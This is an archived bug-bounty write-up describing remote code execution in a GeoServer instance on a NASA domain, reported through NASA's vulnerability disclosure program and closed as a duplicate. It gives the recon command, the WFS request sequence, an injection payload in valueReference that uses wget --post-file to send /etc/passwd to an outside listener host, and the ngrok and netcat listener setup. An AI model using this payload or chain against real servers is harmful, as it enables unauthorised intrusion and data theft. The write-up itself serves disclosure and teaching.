# How i hacked NASA? NASA VDP.

- **Source URL:** https://medium.com/@momos1337/how-i-hacked-nasa-bug-bounty-6975b833eb45?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240814063437/https://medium.com/@momos1337/how-i-hacked-nasa-bug-bounty-6975b833eb45
- **Fetched:** 2026-12-16
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6933 (id 6933)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How i hacked NASA? at NASA VDP

MA STORY P1 DUPLICATE NASA VDP :(


*“Remote Code Execution”*

first i think nasa use maps features most like arcgis/geoserver etc. okayy i use dirsearch first

*dirsearch -u “domainasa.gov”*

and i found this :3

how to exploit this?

add request parameter with value GetPropertyValue

[https://nasadomain.gov/path?request=GetPropertyValue](https://nasadomain.gov/path?request=GetPropertyValue)

okay but i dont know value for parameter typeName lets find to index web

WTFFF ?!! 401 Auth :(, eitssss waitttttt i think i can find typeName from layer use this

[https://nasadomain.gov/path?request=ListStoredQueries&service=wfs&version=2.0](https://nasadomain.gov/geoserver/wfs?request=ListStoredQueries&service=wfs&version=2.0.0).0

HAHAHAHAA I GOTTTT THIS :3 OKAY NEXT I USE cite:places for value parameter typeName

*https://nasadomain.gov/path?request=GetPropertyValue&typeName=cite:places*

response: *No valueReference specified*

vuln on param valueReference next i use this payload to get /etc/passwd

*valueReference=exec(java.lang.Runtime.getRuntime(),’wget%20 — post-file=/etc/passwd%20example.listener.com’)*

run ngrok first :

*ngrok http 1337*

forward to nc

*nc -lnvp 1337*

run again or reload the page

Timeline:

Submitted: 19 Jul 2024 15:48:27 UTC

Unresolved: 19 Jul 2024 18:05:47 UTC

Resolved & Duplicate : 07 Aug 2024 16:48:35 UTC

thanks n sorry bad english :3
